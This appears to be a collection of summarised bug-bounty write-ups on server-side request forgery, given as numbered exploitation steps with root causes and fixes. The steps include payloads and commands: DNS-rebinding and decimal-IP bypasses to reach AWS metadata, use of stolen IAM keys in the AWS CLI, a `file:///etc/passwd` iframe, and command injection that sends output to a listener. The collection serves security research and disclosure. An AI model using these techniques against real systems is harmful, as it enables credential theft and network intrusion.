> Source: https://infosecwriteups.com/story-of-a-1k-bounty-ssrf-d5c4868680f5

---

## SSRF allowlist bypass via DNS rebinding to AWS metadata (CVE-2022-4096, Appsmith)

**Target:** Appsmith < v1.8.1

**Severity/Bounty:** Not stated (CVE, huntr.dev)

1. Appsmith's API/Elasticsearch datasource URLs are fetched server-side; a direct request to internal hosts is rejected as 'host not allowed'.
2. Generate a rebinding hostname (e.g. lock.cmpxchg8b.com/rebinder.html) that alternates between your public IP and `169.254.169.254`.
3. Put the hostname in the datasource URL and hit Run repeatedly - the allowlist check resolves the name to your IP, then the actual fetch resolves it to the metadata IP.
4. On a hit, walk the AWS metadata paths (`/latest/meta-data/...`) and retrieve the instance credentials.
5. Fixed in Appsmith 1.8.1; CVE-2022-4096.
Root cause: The SSRF defence validates the hostname by resolving it once, but the fetch resolves it again - DNS rebinding makes the two resolutions return different IPs, bypassing the allowlist.

> Source: https://basu-banakar.medium.com/ssrf-via-dns-rebinding-cve-2022-4096-b7bf75928bb2

---

## Blind XSS in a PDF generator became SSRF: the Gotenberg parser rendered iframes from file:// ($500)

**Target:** Private program - PDF generation service (Gotenberg)

**Severity/Bounty:** USD 500 (high, split with a duplicate)

1. Find features that render your input into a document: invoices, reports, \"download as PDF\". Inject a plain HTML probe first and confirm it is rendered in the generated file.
2. Fire a blind-XSS payload through the same field and watch the collector. The hit's URL reveals the renderer: `file:///gotenberg/<hash>/index.html` - the PDF engine is Gotenberg (headless Chromium).
3. Because the renderer is a browser with local file access, treat it as SSRF. Inject `<iframe src=\"file:///etc/passwd\" width=800 height=800>` into the HTML that gets converted.
4. Download the generated PDF - the iframe content is rendered into the document, disclosing `/etc/passwd`.
5. Escalate along the usual local-file targets (`/proc/self/environ`, app config, cloud metadata via `http://169.254.169.254/`) and note the DEF CON 27 \"Owning the clout through SSRF and PDF generators\" talk for the pattern.
6. Report the renderer's unrestricted `file://` and internal-network access.
Root cause: The PDF generation service renders attacker HTML in a headless browser without blocking file:// or internal schemes, so HTML injection inside a document becomes local file read and SSRF.

> Source: https://akashc99.medium.com/blind-xss-to-ssrf-e2bc579976d

---

## SSRF to full AWS takeover: decimal IP bypassed the WAF, IAM keys enumerated the internal network

**Target:** Private program - Indian consumer app with 50M users

**Severity/Bounty:** Not stated (bounty pending)

1. Find the SSRF: a `POST /api/v1/json` request carries a `path` parameter holding a JSON URL. Replace the whole value with a Burp Collaborator URL - the callback confirms a full-read SSRF.
2. Test cloud metadata: `http://169.254.169.254/latest/meta-data/` returns a 403. Check the response headers/body - the block is Cloudflare (WAF), not the app, so it is bypassable.
3. Try the classic metadata bypasses: decimal IP (`http://2852039166` = 169.254.169.254), octal/hex forms, and DNS names. The decimal form passed the WAF.
4. Read `/latest/user-data` (bootstrap secrets), then the IAM role credentials under `/latest/meta-data/iam/security-credentials/<role>`.
5. Export the credentials and use the AWS CLI: `aws ec2 describe-instances` (add the session token as well). Save the output.
6. Extract every IPv4 address from the output, de-duplicate (3,774 IPs here), and feed them to the same SSRF endpoint with Burp Intruder - this maps the internal network.
7. Reach 200+ internal web services: employee PII, internal login panels, dashboards. Do NOT go further (the author stopped; a port sweep would be 225 hosts x 65,535 ports).
8. Report the SSRF with the chain: WAF bypass -> metadata -> IAM -> internal enumeration.
Root cause: The server-side URL fetch accepts arbitrary hosts, and the metadata endpoint was only protected by a WAF string match, so a decimal-encoded IP reaches AWS IMDS and the instance's IAM role credentials.

> Source: https://basu-banakar.medium.com/ssrf-that-allowed-us-to-access-whole-infra-web-services-and-many-more-3424f8efa0e4

---

## SSRF chained into command injection through the PDF 'record' parameter

**Target:** Employee record management site (redacted)

**Severity/Bounty:** Not stated (rewarded)

1. Download an employee record as PDF and capture the request: `GET /employeeRecord/?record=XYZ.pdf`.
2. Replace the value with a Burp Collaborator URL - `?record=http://<collab>` - and watch the callback: the server fetches arbitrary URLs (SSRF).
3. Append a shell metacharacter and a command to the same value: `?record=http://<collab> | echo hello`.
4. The command output arrives in Collaborator, proving the parameter is interpolated into a shell command (command injection) behind the PDF renderer.
5. Escalate with `id`, file reads and a reverse shell to show the web user's privileges, then stop.
6. Report the chain as one finding: validate/allowlist the record value, never pass it to a shell, and drop privileges in the PDF generator.
Root cause: The record parameter is fetched server-side without validation and then concatenated into a shell command used by the PDF generator, so an attacker controls both the outbound request and the command line.

> Source: https://medium.com/@rajqureshi07/the-story-of-how-i-was-able-to-chain-ssrf-with-command-injection-vulnerability-ef31feb30ea9

---

## PDF-report status_url SSRF: file:// blocked by Akamai, /proc/net/arp still mapped the internal network

**Target:** Marketing/reporting subdomain (redacted)

**Severity/Bounty:** Not stated (full-read SSRF)

1. Click the "PDF report" button and inspect the request: it carries a `status_url` parameter that the backend fetches while rendering the report.
2. Replace it with `https://<collab>/` and confirm the hit - full-read SSRF, the fetched body comes back in the report.
3. Try `file:///etc/passwd`: Akamai blocked the well-known paths with a 403. Do not stop there - request OS-specific, non-obvious files instead: `/etc/redhat-release`, `/etc/sysconfig/network`, `/proc/net/arp`, `/proc/net/route`, `/proc/self/environ`.
4. `/proc/net/arp` returned the local ARP table with internal IPs; build the internal ranges from it (172.31.0.0/23 and 172.31.8.0/23 here).
5. Sweep those addresses with the same `status_url` parameter (bounded and in scope) and read the replies. Match returned hostnames/banners to the target and map internal services.
6. Report the read-back proof, the file-read primitive and the internal-host discovery, and note that the WAF only blocked a short list of paths.
Root cause: The report generator fetched a client-supplied `status_url` server-side without an allowlist and echoed the response into the PDF, and the WAF only matched a handful of well-known local-file paths.

> Source: https://basu-banakar.medium.com/exploiting-non-cloud-ssrf-for-more-fun-profit-3597934518c8

---

## The logo URL parameter was fetched server-side, so pointing it at your host leaked the application's egress IP

**Target:** SaaS platform (bug bounty, redacted)

**Severity/Bounty:** EUR 400

1. In Settings -> "My Business" there is an "Add Logo" feature; upload an image and watch the two requests in Burp: the upload, and the save that carries a `LogoUrl` parameter holding the cloud URL of the stored picture.
2. Replace `LogoUrl` with a URL you control (a picture on your own server) and save - the UI renders your image, which means the server fetched it, not the browser.
3. Open the image in a new tab: the request comes from the application's infrastructure, so your server learns the server's egress IP (and you can see the internal source address in the headers).
4. Push it further if the rules allow: point `LogoUrl` at internal addresses (169.254.169.254, 127.0.0.1, 10.x) and at file endpoints, and watch for timing differences and error messages - but keep the proof minimal.
5. Report as SSRF with an information-disclosure impact (egress IP/internal network), and note that the logo URL must be restricted to the storage bucket it came from.
Root cause: The logo URL parameter was fetched by the server and rendered without restriction, so it could be pointed at any host and the response revealed the application's internal egress address.

> Source: https://medium.com/@asharm.khan7/security-report-write-up-cors-logo-url-bypass-leads-to-ip-stealing-bounty-400-fa6907c06ef5

---

## The OpenID Connect `request_uri` parameter made the identity provider fetch an attacker URL server-side

**Target:** Keycloak-based identity endpoint (CM.com sandbox, reported to Intigriti)

**Severity/Bounty:** High (SSRF from the identity provider)

1. The authorization endpoint accepts the OIDC `request_uri` parameter: `https://sso.sandbox.pay.cm.com/auth/realms/master/protocol/openid-connect/auth?scope=openid&response_type=code&redirect_uri=valid&state=...&client_id=security-admin-console&request_uri=https://your-listener/`.
2. The server fetches that URL itself and the content it returns is included in the answer - the request comes from the identity provider, not from you.
3. Confirm with a listener: the callback arrives, and the response body contains what your server served.
4. A ping-back is only the start: from there the usual SSRF checks apply - internal addresses, cloud metadata, alternate schemes - and the provider's own trust relationships (it can reach other realm/admin endpoints) make this more than a blind fetch.
5. Report with the exact authorization URL and the callback evidence; the IdP must ignore or strictly allowlist `request_uri` (it exists for signed request objects, not for arbitrary fetching).
Root cause: The OpenID Connect authorization endpoint fetched the client-supplied `request_uri` server-side, turning the identity provider into a request proxy.

> Source: https://medium.com/@24bkdoor/update-on-cm-com-ssrf-that-was-reported-to-intigriti-bug-bounty-platform-8dd7f840c6a2

---

## A GraphQL 'is this URL reachable' query became a blind SSRF oracle, and DNS rebinding turned it into an internal port scanner

**Target:** HackerOne program (API gateway with GraphQL)

**Severity/Bounty:** High (internal network reconnaissance)

1. Re-read the Burp HTTP history for requests that carry a URL: `POST /agw/graphql?op=UrlReachableVerifierQuery&client_trace_id=...` with the body `{"operationName":"UrlReachableVerifierQuery","variables":{"url":"http://xxx/"},"query":"query UrlReachableVerifierQuery($url: String!) { verifyUrlReachable(url: $url) { ... on UrlReachableResult { __typename } ... on GenericError { __typename } __typename }"}`.
2. The server fetches that URL: point it at your Collaborator and two source IPs call back - a blind SSRF, with only `url` and `__typename` echoed back.
3. Google Cloud metadata needs a `Metadata-Flavor: Google` header you cannot set, and redirects/short links are filtered - so the direct route to the metadata service is closed.
4. Open the GraphQL schema instead: the `op` value in the query string looked like a field name, and using `UrlReachable` as the requested field came back as `Reachable` - a boolean oracle for "can the server reach this host:port".
5. Bypass the address restriction with DNS rebinding: point a hostname you control at the metadata IP (Ceye-style), and the same query answers `Reachable`.
6. Use the oracle as a port scanner: walk 127.0.0.1 and the internal ranges on the interesting ports - in the write-up port 80 was reachable and the others were not.
7. Report the chain: an unauthenticated or low-privilege URL-fetching query, an oracle that answers with reachability, and a rebinding bypass. The fix is an egress allowlist plus DNS-pinning (resolve once, connect to the resolved address) and a check that rejects private ranges.
Root cause: The application fetched attacker-supplied URLs and exposed the result as a boolean GraphQL field, and DNS rebinding defeated its address restrictions, turning a blind SSRF into an internal port scanner.

> Source: https://medium.com/@kerstan/how-i-discovered-ssrf-on-hackerone-program-7bbe72334f74

---

## A PDF generator with a `url=` parameter gave the cloud metadata service, and with it the S3 buckets

**Target:** API-driven application on AWS (bug bounty)

**Severity/Bounty:** Critical (AWS credentials and S3 access)

1. Recon with Google dorking instead of the usual tools: `site:*.target.tld` (add stars for deeper levels, e.g. `site:*.*.target.tld`) and look for endpoints that take a URL.
2. The hit: `https://int.target.tld/pdf.axd?url=target.tld` - a PDF renderer that fetches whatever URL you give it. The response even leaked the developer's own error page, which confirmed the feature was still in development.
3. Point `url` at the cloud metadata service: `url=169.254.169.254/latest/meta-data` - the response body is the directory listing, so the SSRF is not blind.
4. Walk down to the role credentials: `url=169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance` returns the access key, secret key and session token.
5. Use them: export `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` and `AWS_SESSION_TOKEN`, then `aws s3 ls` lists the buckets, and the objects can be listed/downloaded.
6. Report with the two requests and the bucket listing (names only - do not download customer data), and stress that the renderer must resolve the hostname itself, reject private ranges and cloud metadata addresses, and pin the DNS answer.
Root cause: The PDF rendering endpoint fetched attacker-supplied URLs without restriction, which exposed the instance metadata service and therefore the AWS role credentials that opened the storage buckets.

> Source: https://medium.com/@ar_hawk/from-google-dorking-to-unauthorized-aws-account-access-and-account-takeover-89eb2b9d284f

---

## Microsoft Designer's image endpoint fetched any URL and returned the Graph API response

**Target:** Microsoft Designer (bug bounty)

**Severity/Bounty:** High (server-side fetch of arbitrary URLs, OneDrive data exposure)

1. While hunting for IDORs, the tester found an endpoint that takes a URL parameter and fetches it server-side; a request for an internal metadata URL produced a parsing error, which is the first sign of a blind SSRF.
2. Rather than hammering the metadata service, read the response of a legitimate request: the endpoint returns a JSON document describing a drive item, and the `@odata.context` shows exactly whose data it is (`https://graph.microsoft.com/v1.0/$metadata#users('<account>')/drive/special('approot')/children`).
3. That means the fetcher is not a plain proxy - it passes the fetched URL into the Graph API - so the response leaks the file names, the share-point ids and the `@microsoft.graph.downloadUrl` values of the user's OneDrive.
4. Point the parameter at other Graph URLs and other hosts: the server retrieves them and hands the body back, which is a full-read SSRF with a Microsoft session attached to it.
5. Report with the error case, the JSON structure and the two or three URLs you used; do not download the OneDrive content itself.
6. Takeaway: when a parameter is fetched server-side, always look at the shape of the answer - a JSON document that names the account proves which credentials the fetch used.
Root cause: The image-fetching endpoint of the design application fetched arbitrary URLs with the user's own Graph context, so the response exposed OneDrive file names and download URLs and turned the fetch into a full-read SSRF.

> Source: https://medium.com/@soufianehabti/unveiling-the-secrets-ssrf-adventures-in-microsofts-ai-playground-26c7872b32fc

---

## Blind SSRF internal port scan via referral link - DNS+HTTP vs DNS-only differential on appended ports

**Target:** program with user-referral feature

**Severity/Bounty:** -> (under review)

1. Put your collaborator/interactsh URL as the referral code/URL parameter - a plain visit triggers nothing server-side.
2. CREATE A NEW ACCOUNT using the referral link - the server then fetches the referral URL: an HTTP callback hits the collaborator (blind SSRF on registration, not on link save).
3. For internal port scanning, register the referral with a port appended: <collaborator-domain>:443 -> account creation yields BOTH a DNS and an HTTP hit.
4. Retry with a port that is certainly closed (e.g. :21) -> only a DNS resolution, no HTTP callback.
5. The DNS+HTTP vs DNS-only differential reliably maps open vs closed internal ports through the blind SSRF.

Root cause: The referral URL is fetched server-side during new-account registration without allowlist validation, and the fetch behavior (HTTP completion vs DNS-only failure) leaks internal port state.

> Source: https://medium.com/@abhishek8602314652/a-unique-ssrf-hunt-invite-user-functionality-vulnerable-to-blind-ssrf-attack-c6804b2b398b

---

## NASA AWS SSRF - a helper domain resolving to 169.254.169.254 beats IP filters

**Target:** *.target.gov NASA program (Bugcrowd VDP)

**Severity/Bounty:** critical (AWS metadata credentials)

1. Enumerate broadly: amass enum -passive, sublist3r, subfinder, crt.sh, plus ffuf vhost fuzzing (-H 'Host: FUZZ.target.gov') - about 60 subdomains collected.
2. Run nuclei over the list with headless templates: nuclei -l targets.txt -fr -sa -headless -c 100 -o nuclei.out -H 'User-Agent: Mozilla/5.0 ...' - the stale dev/staging estate (visdev, visstaging, visdev72, visstaging7 - all Apache on AWS ELBs) is where the bugs live.
3. Find the SSRF-suspect parameter on one of the deprecated applications (a url-style parameter).
4. The metadata IP is well known (169.254.169.254) but IP literals are often filtered - prepare a HELPER DOMAIN under your control that resolves to the metadata IP (e.g. aws.yourdomain.com -> 169.254.169.254) and use it as BOTH the url parameter value and the Host header.
5. The response lists the metadata service versions - browse /latest/meta-data/ to read hostname (leaks the internal instance IP) and IAM data.
6. Pull the credentials path /latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance - returns AccessKeyId, SecretAccessKey and Token (usable in the AWS CLI for infrastructure takeover, depending on the instance role).
7. STOP at evidence: do not actually use the AWS credentials - collect the proof and report (scope/legal discipline).
8. Same nuclei pass also yielded a subdomain takeover (meteor-takeover template on a dangling 2022-era host) and an XSS - run the full default template set, not just one class.
9. Technique: (1) a DNS helper pointing at 169.254.169.254 converts IP-filtered SSRF into hostname SSRF; (2) government/legacy estates keep deprecated dev+staging subdomains alive on cloud infra - they are the highest-yield SSRF surface; (3) IMDSv1 paths under /latest/meta-data/identity-credentials/ expose instance role credentials directly.

Root cause: A deprecated NASA subdomain allowed server-side requests to arbitrary hosts, and the AWS EC2 metadata service exposed the instance's IAM credentials because the SSRF filter blocked IP literals but not attacker-controlled hostnames resolving to the metadata IP.

> Source: https://nickguitar.medium.com/hacking-nasa-critical-ssrf-subdomain-takeover-xss-699be0ce3c06

---

## .git on staging to blind SSRF to the internal admin API - the full code-review chain

**Target:** travel company (target.com + targetstg.com staging)

**Severity/Bounty:** -> (internal admin API access: permission upgrades, account deletion)

1. Recon with an asset split: SSL certificates reveal two roots - target.com (prod) and targetstg.com (staging); enumerate subdomains via crt.sh, dnsdumpster, Sublist3r, Subfinder; enrich with the Shodan API for passive port data piped into httpx.
2. Browse the staging subdomains - the Trufflehog BROWSER EXTENSION flags a .git directory exposed on one of them.
3. Recover the repository with GitTools (dumper + extraction scripts) - full source code now in hand.
4. Code review the loot: config.php holds the cookie ENCRYPTION KEY (ATO potential); constants.php holds credentials for Mail, SMS, PayPal, Telegram, MySQL and a Proxy; the code also documents internal-only API endpoints (10.0.10.51) that assume no authentication because 'only internal callers can reach them'.
5. Hunt for sinks by impact: in PHP look for exec/shell_exec/passthru/system (RCE); find instead a curl_exec sink whose $path flows from user input - a blind SSRF candidate.
6. Validate the blind SSRF with a webhook (webhook.site): 'hook' a blog post on the target to your address - the callback confirms requests are sent on behalf of blog.target.com.
7. Verify internal reachability with a TIME-BASED oracle: requests to a VALID IP take ~2 seconds, to an invalid one <1 second - the blog server can reach the internal network.
8. Send GET requests (no parameters, non-destructive) to 10.0.10.51 on the ports found in the code - the internal API answers: per the code, unauthenticated GET calls can upgrade account permissions and delete other users' accounts.
9. Also confirmed in review: a CodeIgniter SQLi via a POST parameter (framework protections bypassed in this code path), exploitable with a free client account.
10. Technique: (1) staging domains are separate roots - enumerate them as their own scope; (2) the Trufflehog extension watches your browsing for exposed .git/secrets for free; (3) internal-only APIs usually have NO auth - any SSRF into the internal network becomes admin; (4) validate blind SSRF with a webhook, then validate internal reachability with a response-time oracle before touching internal targets; (5) read the recovered code for the internal IP/port list - it is the SSRF target map.

Root cause: An exposed .git directory on staging disclosed the source code, credentials and the location of an unauthenticated internal API, and a curl_exec sink in the blog allowed blind SSRF into that internal network, reaching admin-capable endpoints.

> Source: https://medium.com/@red.whisperer/sqli-ssrf-and-code-secrets-all-in-one-a387c734c84f

---

## xmlrpc.php at an unusual path - pingback.ping as a blind-SSRF oracle

**Target:** www.target.com (external BBP)

**Severity/Bounty:** accepted medium + voucher

1. While hunting cache bugs, notice a response referencing an unusual URL: https://www.target.com/about-us/xmlrpc.php - WordPress's xmlrpc.php exposed at a NON-root path.
2. Open it in the browser: the XML-RPC endpoint page loads.
3. Reload with the request intercepted, send to Repeater, change the method to POST.
4. Enumerate available methods with: <methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
5. Fire the SSRF via pingback.ping: <methodCall><methodName>pingback.ping</methodName><params><param><value><string>https://<collaborator-or-interactsh-host></string></value></param><param><value><string>http://<any-valid-page-of-the-site></string></value></param></params></methodCall>
6. A faultCode 0 response means the pingback request was accepted; the collaborator/interactsh interaction (server-side HTTP request) confirms blind SSRF.
7. Report; accepted medium severity with a voucher reward.
8. Technique: (1) xmlrpc.php is not only at / - references inside responses (redirects, sitemaps, cached pages) reveal it at custom paths like /about-us/xmlrpc.php; (2) system.listMethods is the always-available enumeration call; (3) pingback.ping needs a second VALID site URL as the pingback source-verification target - supply any real page of the same site; (4) faultCode 0 + callback = reportable blind SSRF even with no visible response reflection.

Root cause: The WordPress XML-RPC interface was exposed at a non-standard path and allowed unauthenticated pingback.ping calls, making the server issue arbitrary outbound HTTP requests (blind SSRF).

> Source: https://medium.com/@mohamed0xmuslim/how-i-get-an-easy-blind-ssrf-by-just-reading-writeups-a5459bbdf96d

---

## Workflow API-call task SSRF - DNS rebinding past the filter, IMDSv2 tokens past the 401

**Target:** cloud banking platform (private program)

**Severity/Bounty:** initially rejected as blind; accepted after IMDSv2 escalation - $500

1. The Process feature of the platform lets users build task automations; one task type is API Call, where the user specifies the Host and the method (and, crucially, custom headers).
2. First try: GET http://169.254.169.254 for AWS instance metadata - 403 (the host filter blocks link-local).
3. Standard bypasses all fail: IP obfuscation (IPFuscator decimal/hex/octal forms), a public redirector pointing at 169.254.169.254 (nicob.net/redir6a), IPv6 forms.
4. DNS rebinding: generate a domain alternating between a Google IP and 169.254.169.254 with lock.cmpxchg8b.com/rebinder.html (TTL-based rebind); use it as the API Call host - after several tries the response changes to 401 with server: EC2ws - the internal AWS metadata endpoint is reached (blind).
5. Reported as blind SSRF - rejected by the program.
6. Escalate: per AWS docs, IMDSv2 requires a token - send X-aws-ec2-metadata-token-ttl-seconds: 21600 to obtain a token, then send X-aws-ec2-metadata-token: <token> with each metadata request. The API Call task allows CUSTOM HEADERS - add both.
7. With the rebinder domain plus the two headers, the full EC2 metadata is returned - the report is updated, accepted, $500.
8. Technique: (1) workflow/automation engines' API Call and webhook tasks are full-featured HTTP clients - user-specified host, method AND custom headers make them prime SSRF surfaces with escalation options most SSRF sinks lack; (2) when the host filter blocks link-local, DNS rebinding (public rebinder tools) is the reliable fallback after obfuscation and redirect tricks fail; (3) a 401 from 169.254.169.254 means IMDSv2 is enforced - do not stop at blind: the token dance (TTL header then token header) is expressible anywhere you can set custom headers; (4) a rejected blind-SSRF report can be reopened by demonstrating data return - deepen the PoC before accepting the rejection.

Root cause: The automation feature's API Call task performed server-side requests to user-specified hosts with user-specified headers, blocking link-local addresses by literal IP matching (defeated by DNS rebinding) while exposing the IMDSv2 token headers needed to read the AWS instance metadata.

> Source: https://medium.com/@oXnoOneXo/a-story-of-a-nice-ssrf-vulnerability-51e16ff6a33f

---

## Dynamic {hostName} endpoint SSRF - Envoy timing oracle to enumerate the fix's allowlist, own-CloudFront-distribution bypass, and internal-service harvesting via DNS

**Target:** social platform with 80M+ users (public HackerOne program; millions of users' records accessed)

**Severity/Bounty:** critical (millions of user records, multiple internal panels)

1. Mine the JS for dynamic endpoints with placeholder segments - WORKSPACE: "/api/client/workspaces/find/{hostName}" - a path placeholder that becomes the fetched host is an SSRF candidate.
2. Request /api/client/workspaces/find/attacker.com: the server fetches https://attacker.com/api/v1/workspaces/find/ and REFLECTS the response - full SSRF; the proxied request also carried the user's cookies (an ATO vector on its own).
3. The protocol is hardcoded (axios baseURL "https://" + host, path /api/v1/workspaces/find/<host>) - bypass with redirect-following: axios follows 3xx by default, so serve a 302 at your callback to https://127.0.0.1 or http://internal-host and the fetch follows to plain-http internal targets.
4. Map internal services through error differentials: ECONNREFUSED (port closed), EPROTO wrong-version-number (non-TLS service on that port), timeout ~8s (unreachable) vs ~1s (reachable) - found localhost:3000 (the app itself) and localhost:9090 (fuzz to /metrics = Prometheus with request logs - a free status-code oracle for every proxied request).
5. After the fix (hostname allowlist; non-2xx upstreams hidden as empty 404s): build a whitelist-membership oracle from the X-Envoy-Upstream-Service-Time response header - invalid domain 7-16 ms (no upstream request sent), valid-but-non-2xx >20 ms, valid+200 >500 ms; average several samples per candidate.
6. Enumerate allowlist candidates from the target's own DNS: collect the CNAME targets of the target's subdomains (*.cloudfront.net, *.github.io, *.zendesk.com, vendor domains).
7. Find *.cloudfront.net is allowed: create YOUR OWN CloudFront distribution pointing at your server - xxxattackerxxx.cloudfront.net passes the allowlist (shared-infrastructure suffix) and the SSRF is reborn with redirect control restored.
8. Harvest internal IPs without blind /16 scanning: resolve ALL the target's subdomains and keep the private-range answers (172.31.0.0/16) - internal-service1.target.com -> 172.31.11.190 (Nexus), Vminsert, Pushgateway (exposes K8s namespaces/service names for svc.cluster.local DNS brute force), Alertmanager.
9. Land the impact: fuzz internal-service.target.com:80 (answered "It's alive!") to find /applications - the internal twin of the per-user-authorized /api/v1/profile/applications endpoint, with NO authorization: all users' records via /applications/<ID>.
10. Technique: (1) placeholder path segments in JS route tables are fetch-host injection points; (2) when a library hardcodes the scheme, its DEFAULT redirect-following is the scheme bypass - maxRedirects:0 is the fix to look for; (3) proxy/edge timing headers (X-Envoy-Upstream-Service-Time) leak whether an upstream fetch actually happened - a whitelist-membership side-channel invisible in status codes; (4) allowlists that accept a shared-infrastructure domain (*.cloudfront.net, *.github.io) are bypassable by anyone who can create a subdomain there - treat CDN/PaaS suffixes in allowlists as attacker-registrable; (5) the org's own public DNS is the internal-network map - resolve everything and keep the private-IP answers; (6) internal twins of public endpoints often drop the authorization layer - fuzz internal services for the unauthenticated version of a known authorized endpoint.

Root cause: A workspace-lookup endpoint fetched a client-controlled hostname server-side (axios, hardcoded https, redirects followed by default), and the post-fix allowlist trusted shared-infrastructure domains (cloudfront.net) that attackers can register subdomains on, while internal services mirrored public endpoints without their authorization checks.

> Source: https://medium.com/@skycer_00/full-blown-ssrf-to-gain-access-to-millions-of-users-records-and-multiple-internal-panels-3719d9b802e9

---

## Canary-token PDF upload as an origin-IP oracle - file-parser fetches reveal the real server behind CDN/WAF

**Target:** .gov application (pentest engagement; PDF/image upload with a preview-parsing feature)

**Severity/Bounty:** pentest finding (edge-protection bypass demonstrated; direct origin access confirmed)

1. Identify a file-processing feature: an upload that generates previews or extracts text from PDFs (common in financial, educational and legal portals) - any parser that renders or processes the file server-side.
2. Build the canary: visit canarytokens.org/nest/, generate a token in a format the app accepts (PDF for preview features, PNG/JPG for profile-picture uploads), download the token file.
3. Upload the canary file through the app's upload feature and trigger the function that PROCESSES it (open the preview, view the file-listing entry).
4. The PDF rendering library automatically fetches the external reference inside the canary PDF - the request comes from the REAL BACKEND server, not the CDN/WAF tier, so the canary alert (email) carries the origin server's IP address.
5. With the origin IP: access the application directly via the IP instead of the domain - the CDN and WAF are bypassed entirely; port-scan the origin for exposed services, admin panels and undocumented APIs; target internal services never meant to be publicly reachable.
6. Technique: (1) canary-token files turn any server-side file parser that follows external references (PDF preview, DOCX/SVG processors) into an origin-IP oracle - the fetch is the leak, and it is invisible to edge logs; (2) the same upload surfaces that accept images often process PDFs - pick the token format to match the accepted types, and assess format-validation controls for stricter scenarios; (3) the reveal is bidirectional intelligence: the canary hit also CONFIRMS the parser follows external references at all (an SSRF primitive in itself - the origin-IP leak is just its most reliable product); (4) pair the leaked IP with direct-IP access to enumerate what the edge was hiding (extra ports, admin panels, origin-only endpoints).

Root cause: The application's file-processing backend fetched external references embedded in uploaded files (canary-token PDFs) directly from the origin network, so the outbound request exposed the real server IP behind the CDN/WAF, defeating edge protection that assumed all traffic traverses the CDN.

> Source: https://medium.com/@vedgeta2/how-a-pdf-file-can-expose-your-applications-real-ip-even-with-cdn-and-waf-754f4ccd6993
